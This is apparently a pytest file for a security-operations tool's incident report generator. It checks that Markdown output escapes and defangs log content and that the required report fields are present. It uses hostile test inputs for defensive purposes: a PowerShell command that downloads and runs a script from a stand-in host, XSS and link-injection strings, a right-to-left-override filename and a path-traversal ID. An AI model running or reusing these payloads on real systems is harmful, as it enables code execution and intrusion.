"""Incident report generator (Phase 9): safe Markdown, every field spec Module 6 requires, analyst
conclusions, CLI and the committed example reports."""

import json
import re
from datetime import datetime, timezone
from pathlib import Path

import pytest
from builders import POWERSHELL, process, task_created, task_xml
from fp_dataset import BASELINE_PATH, REVIEW_PATH
from scenario6_dataset import DATASET_PATH

from soc_engine.datasets import MANIFEST
from soc_engine.falsepositives import build_baseline, load_allowlist
from soc_engine.parser import parse_file
from soc_engine.reports import (
    RESPONSE,
    Conclusion,
    Markdown,
    build_report,
    defang_indicator,
    investigate,
    missing_fields,
    render_markdown,
    safe,
    write_report,
)
from soc_engine.reports import __main__ as cli
from soc_engine.reports.markdown import MAX_LENGTH
from soc_engine.rules import ALL_RULES
from soc_engine.severity import DEFAULT_ENVIRONMENT_PATH, load_environment
from soc_engine.threatintel import load_feeds

ENVIRONMENT = load_environment(DEFAULT_ENVIRONMENT_PATH)
GENERATED_AT = datetime(2026, 1, 12, 13, 0, tzinfo=timezone.utc)
EXAMPLES_DIR = Path(__file__).resolve().parents[2] / "investigation-reports" / "examples"
PUNCTUATION = re.compile(r"[!-/:-@\[-`{-~]")


def unescape(markdown: str) -> str:
    """What a CommonMark renderer shows for backslash-escaped text."""
    return re.sub(r"\\([!-/:-@\[-`{-~])", r"\1", markdown)


def unescaped_positions(text: str, characters: str | None = None) -> list[int]:
    """Where characters (default: any ASCII punctuation) appear NOT protected by a backslash."""
    found, position = [], 0
    while position < len(text):
        if text[position] == "\\":
            position += 2  # the backslash and the character it protects
            continue
        character = text[position]
        if (character in characters) if characters else PUNCTUATION.match(character):
            found.append(position)
        position += 1
    return found


def unescaped_punctuation(text: str) -> list[str]:
    """ASCII punctuation NOT protected by a backslash: each could start Markdown syntax."""
    return [text[position] for position in unescaped_positions(text)]


def report_for(events, sources=("test.jsonl",), conclusion=None, **settings):
    """(report dict, Markdown) for each incident in events."""
    investigations = investigate(events, ENVIRONMENT, load_allowlist(), store=load_feeds(), **settings)
    reports = [build_report(item, ENVIRONMENT, sources, conclusion, GENERATED_AT) for item in investigations]
    return [(report, render_markdown(report)) for report in reports]


@pytest.fixture(scope="module")
def scenario6():
    return report_for(list(parse_file(DATASET_PATH)), [DATASET_PATH.name])


# ---------------------------------------------------------------- safe Markdown


@pytest.mark.parametrize(
    "text",
    [
        "| a | b |",
        "[click me](http://evil.example/x)",
        "![image](https://evil.example/pixel.png)",
        "<img src=x onerror=alert(1)>",
        "<!-- hidden comment -->",
        "# Fake heading",
        "- fake list item",
        "1. fake numbered item",
        "`code` and **bold** and _italic_ and ~~struck~~",
        "$\\int x$ maths",
        "&#x202E; entity",
        "C:\\Users\\bob\\AppData\\Local\\Temp\\u.ps1",
        "line one\nline two\r\nline three",
        "invoice\u202efdp.exe",  # right-to-left override: shows as invoiceexe.pdf
        "zero\u200bwidth and tab\there",
        "www.evil.example and https://evil.example and ftp://files.example",
    ],
)
def test_safe_text_can_never_become_markdown_or_html(text):
    shown = safe(text)

    assert unescaped_punctuation(shown) == []  # CommonMark shows every escaped character as itself
    assert "\n" not in shown and "\r" not in shown and "\u202e" not in shown and "\u200b" not in shown
    assert "http://" not in unescape(shown) and "https://" not in unescape(shown)


def test_safe_text_shows_what_the_log_said():
    assert unescape(safe("invoice\u202efdp.exe")) == "invoice(U+202E)fdp.exe"
    assert unescape(safe("a\nb\r\nc")) == "a\\nb\\nc"
    assert unescape(safe("see https://evil.example and www.evil.example")) == (
        "see hxxps://evil.example and www[.]evil.example")
    assert unescape(safe("C:\\Temp\\run.bat | more")) == "C:\\Temp\\run.bat | more"
    long_text = "A" * (MAX_LENGTH + 50)
    assert unescape(safe(long_text)) == "A" * MAX_LENGTH + " ... (50 more characters)"
    assert safe(None) == "-"
    assert safe(Markdown("[T1059](https://attack.mitre.org/techniques/T1059)")) == (
        "[T1059](https://attack.mitre.org/techniques/T1059)")


@pytest.mark.parametrize(
    ("kind", "value", "expected"),
    [
        ("ip", "203.0.113.80", "203.0.113[.]80"),
        ("domain", "cdn.example.net", "cdn.example[.]net"),
        ("url", "http://payload.example.org/stage2.ps1", "hxxp://payload.example[.]org/stage2.ps1"),
        ("cidr", "198.51.100.0/24", "198.51.100[.]0/24"),
        ("sha256", "ab" * 32, "ab" * 32),
    ],
)
def test_indicators_are_defanged(kind, value, expected):
    assert defang_indicator(kind, value) == expected


# ---------------------------------------------------------------- required fields


def test_scenario6_report_has_every_required_field(scenario6):
    attack_report, attack = scenario6[0]

    assert missing_fields(attack) == []
    assert "| Incident ID | INC\\-20260112\\-bf6c1137 |" in attack
    assert "| Detection time | 2026\\-01\\-12T09\\:01\\:40Z (UTC;" in attack
    assert "| Affected endpoint | WS01\\.lab\\.local \\(criticality normal\\, user workstation\\) |" in attack
    assert "| Affected user | LAB\\\\bob |" in attack
    assert "| Incident severity | critical (90/100) |" in attack
    assert "| Confidence level | high (100/100) |" in attack
    assert "| Priority | P1: Escalate now" in attack
    assert [row["technique_id"] for row in attack_report["attack"]] == [
        "T1078.002", "T1059.001", "T1053.005", "T1027.010", "T1564.003", "T1110.001", "T1071.001"]
    assert "[T1071.001](https://attack.mitre.org/techniques/T1071/001)" in attack  # a real link
    assert "| cdn\\.example\\[\\.\\]net | domain | malicious |" in attack  # defanged indicator
    assert "Engine's suggestion (not a conclusion): Likely malicious" in attack
    assert len(attack_report["events"]) == 19 and attack_report["status"] == "Pending analyst review"


@pytest.mark.parametrize("file_name", [item.local_path.name for item in MANIFEST])
def test_public_dataset_reports_have_every_required_field(dataset_file, file_name):
    for report, markdown in report_for(list(parse_file(dataset_file(file_name))), [file_name]):
        assert missing_fields(markdown) == [], report["incident_id"]
        assert set(report["sources"]) == {file_name}


def test_a_public_dataset_incident_gets_a_report(dataset_file):
    file_name = "Network_Service_Guest_added_to_admins_4732.evtx"
    reports = report_for(list(parse_file(dataset_file(file_name))), [file_name])

    assert reports, "the 4732 sample holds two admin-group additions"
    for report, markdown in reports:
        assert report["alerts"][0]["rule_id"] == "PY-ACCT-001"
        assert "## MITRE ATT&CK mapping" in markdown and missing_fields(markdown) == []


def test_missing_fields_names_each_gap(scenario6):
    _, markdown = scenario6[1]

    assert missing_fields(markdown.replace("## Recommended response", "## Next steps")) == ["Recommended response"]
    emptied = re.sub(r"^\| Affected user \| .* \|$", "| Affected user | - |", markdown, flags=re.MULTILINE)
    assert missing_fields(emptied) == ["Affected user"]


def test_an_incomplete_report_is_refused(scenario6):
    report = dict(scenario6[0][0], title="")

    with pytest.raises(ValueError, match="lacks Incident title"):
        render_markdown(report)


# ---------------------------------------------------------------- hostile log text


def test_hostile_log_text_stays_inert_in_the_whole_report():
    command = ("powershell.exe -w hidden -ep bypass -c \"IEX (New-Object Net.WebClient).DownloadString("
               "'http://evil.example/a.ps1')\" | # [click](http://evil.example) <img src=x onerror=alert(1)>\n# Owned")
    events = [
        process(at=0, image=POWERSHELL, command_line=command),
        task_created(at=5, name="\\Invoice\u202efdp.exe", xml=task_xml("C:\\Users\\Public\\run.bat")),
    ]

    reports = report_for(events)
    assert [len(report["alerts"]) for report, _ in reports] == [2]  # one logon session: one incident
    for _, markdown in reports:
        assert missing_fields(markdown) == []
        assert "\u202e" not in markdown and "(U+202E)" in unescape(markdown)
        assert "hxxp://evil.example" in unescape(markdown)  # still readable, defanged
        assert unescaped_positions(markdown, "<") == []  # no HTML: the template itself has no "<"
        headings = [line for line in markdown.splitlines() if line.startswith("#")]
        assert all(line.startswith(("# Incident report", "## ", "### ")) for line in headings)
        links = [markdown[position + 2:].split(")")[0] for position in unescaped_positions(markdown, "]")
                 if markdown[position + 1] == "("]
        assert links and all(link.startswith("https://attack.mitre.org/techniques/") for link in links)
        assert "http://" not in markdown  # every other address is defanged and escaped
        assert markdown.count("https://") == len(links)
        for line in markdown.splitlines():
            if line.startswith("|"):
                pipes = len(unescaped_positions(line, "|"))
                assert pipes in (3, 5, 7), line  # 2, 4 or 6 columns: log text adds no column


# ---------------------------------------------------------------- conclusion and response


def test_the_conclusion_stays_pending_until_an_analyst_gives_one(scenario6):
    report, markdown = scenario6[0]
    conclusion = Conclusion("true-positive", "escalate", "J. Analyst",
                            "Logon from 203.0.113.50 confirmed as not the user's | see ticket")

    given = render_markdown(build_report(investigate(list(parse_file(DATASET_PATH)), ENVIRONMENT,
                                                     load_allowlist(), store=load_feeds())[0],
                                         ENVIRONMENT, [DATASET_PATH.name], conclusion, GENERATED_AT))

    assert report["conclusion"]["status"] == "pending" and "Pending analyst review." in markdown
    assert "| Status | Escalated to L2 \\/ incident response by J\\. Analyst |" in given
    assert "| Verdict | True positive\\: malicious or unauthorised activity |" in given
    assert "| Notes | Logon from 203\\.0\\.113\\.50 confirmed as not the user\\'s \\| see ticket |" in given
    assert missing_fields(given) == []


@pytest.mark.parametrize(
    ("verdict", "decision", "analyst", "notes", "problem"),
    [
        ("malicious", "escalate", "J", "evidence here", "verdict must be one of"),
        ("false-positive", "ignore", "J", "evidence here", "decision must be one of"),
        ("false-positive", "close", " ", "evidence here", "needs the analyst's name and notes"),
        ("false-positive", "close", "J", "ok", "needs the analyst's name and notes"),
    ],
)
def test_a_conclusion_needs_a_known_verdict_a_name_and_notes(verdict, decision, analyst, notes, problem):
    with pytest.raises(ValueError, match=problem):
        Conclusion(verdict, decision, analyst, notes)


def test_every_rule_has_response_steps_and_benign_incidents_say_confirm_first():
    assert set(RESPONSE) == {rule.rule_id for rule in ALL_RULES}
    for verify, contain in RESPONSE.values():
        assert verify.endswith(".") and contain.endswith(".")

    baseline = build_baseline(parse_file(BASELINE_PATH))
    reviewed = report_for(list(parse_file(REVIEW_PATH)), baseline=baseline)
    outcomes = {report["false_positive_review"]["outcome"]: report for report, _ in reviewed}
    assert set(outcomes) == {"kept", "downscored", "suppressed"}
    assert any("Confirm the false-positive explanation" in step for step in outcomes["downscored"]["response"]["first_steps"])
    assert outcomes["downscored"]["conclusion"]["engine_suggestion"].startswith("Likely benign")
    assert not any("Confirm" in step for step in outcomes["kept"]["response"]["first_steps"])


def test_report_data_is_json_ready_and_written_by_incident_id(tmp_path, scenario6):
    report, markdown = scenario6[1]

    assert json.loads(json.dumps(report))["incident_id"] == report["incident_id"]
    path = write_report(report, tmp_path / "out")
    assert path.name == f"{report['incident_id']}.md"
    assert path.read_bytes() == markdown.encode("utf-8")
    with pytest.raises(ValueError, match="not used as a file name"):
        write_report(dict(report, incident_id="..\\..\\evil"), tmp_path)


def test_long_timelines_are_cut_in_markdown_only(scenario6):
    report = dict(scenario6[0][0])
    report["events"] = report["events"] * 6  # 114 rows

    markdown = render_markdown(report)

    assert "114 event\\(s\\)" in markdown and "The first 100 are shown" in markdown
    assert len([line for line in markdown.splitlines() if line.startswith("| 2026")]) == 100


# ---------------------------------------------------------------- CLI and examples


def test_committed_examples_match_the_generator(tmp_path, capsys):
    assert cli.main([str(DATASET_PATH), "--out", str(tmp_path), "--generated-at", "2026-01-12T13:00:00Z"]) == 0
    capsys.readouterr()
    generated = sorted(path.name for path in tmp_path.glob("*.md"))

    assert generated == sorted(path.name for path in EXAMPLES_DIR.glob("*.md"))
    for name in generated:
        assert (tmp_path / name).read_text(encoding="utf-8") == (EXAMPLES_DIR / name).read_text(encoding="utf-8"), (
            f"run: python -m soc_engine.reports tests/fixtures/{DATASET_PATH.name} "
            "--out ../investigation-reports/examples --generated-at 2026-01-12T13:00:00Z")


def test_cli_prints_records_conclusions_and_skips_suppressed(tmp_path, capsys):
    assert cli.main([str(DATASET_PATH), "--json"]) == 0
    rows = [json.loads(line) for line in capsys.readouterr().out.splitlines()]
    assert [row["priority"] for row in rows] == ["P1", "P2"]

    assert cli.main([str(DATASET_PATH), "--stdout", "--incident", "INC-20260112-9d86472f", "--verdict",
                     "benign-true-positive", "--decision", "close", "--analyst", "J. Analyst", "--notes",
                     "carol installed the sync tool herself; ticket 42"]) == 0
    text = capsys.readouterr().out
    assert text.count("# Incident report") == 1 and "| Status | Closed by J\\. Analyst |" in text

    assert cli.main([str(REVIEW_PATH), "--out", str(tmp_path)]) == 0
    captured = capsys.readouterr()
    assert "skipped 1 suppressed incident(s)" in captured.err and len(list(tmp_path.glob("*.md"))) == 5
    assert cli.main([str(REVIEW_PATH), "--out", str(tmp_path / "all"), "--include-suppressed"]) == 0
    assert len(list((tmp_path / "all").glob("*.md"))) == 6


@pytest.mark.parametrize(
    ("arguments", "problem"),
    [
        (["--verdict", "true-positive"], "a conclusion needs --incident, --verdict, --decision, --analyst and --notes"),
        (["--incident", "INC-20990101-00000000"], "no incident INC-20990101-00000000"),
        (["--generated-at", "2026-01-12T13:00:00"], "--generated-at needs a time zone"),
    ],
)
def test_cli_reports_bad_options(capsys, arguments, problem):
    assert cli.main([str(DATASET_PATH), "--stdout", *arguments]) == 1
    assert problem in capsys.readouterr().err
